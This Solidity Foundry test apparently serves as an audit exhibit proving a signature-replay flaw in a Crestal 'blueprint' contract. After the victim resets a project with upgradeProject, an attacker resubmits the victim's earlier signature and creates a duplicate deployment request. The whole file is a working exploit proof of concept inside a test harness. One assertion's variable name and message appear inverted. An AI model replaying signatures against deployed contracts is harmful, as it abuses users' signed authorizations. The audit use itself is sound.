// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_211_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        address attacker = makeAddr("attacker");
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        bytes32 pid = keccak256("project-123");
        string memory prop = "base64Proposal";
        string memory url = "https://app.crestal.network";

        // victim signs a deployment request once
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // relayer submits it: project created, requestDeploymentID set
        vm.prank(attacker);
        blueprint.createProjectIDAndDeploymentRequestWithSig(pid, prop, url, sig);

        // sanity: replay without reset should be blocked (project exists)
        vm.prank(attacker);
        (bool revertedNoReset,) = address(blueprint).call(
            abi.encodeWithSelector(
                blueprint.createProjectIDAndDeploymentRequestWithSig.selector, pid, prop, url, sig
            )
        );
        assertFalse(revertedNoReset, "unexpected: replay blocked even without reset");

        // victim resets the project's request IDs (documented function)
        vm.prank(victim);
        blueprint.upgradeProject(pid);

        // attacker replays the SAME victim signature after the reset
        vm.prank(attacker);
        (bool ok,) = address(blueprint).call(
            abi.encodeWithSelector(
                blueprint.createProjectIDAndDeploymentRequestWithSig.selector, pid, prop, url, sig
            )
        );
        assertTrue(ok, "replay after upgradeProject was blocked: no vulnerability");

        // if replay succeeded, a second deployment request now exists for same project
        // (latestDeploymentRequestID overwritten / duplicate request recorded)
        assertTrue(
            blueprint.totalDeploymentRequest() >= 2, "no duplicate deployment request recorded"
        );
    }
}
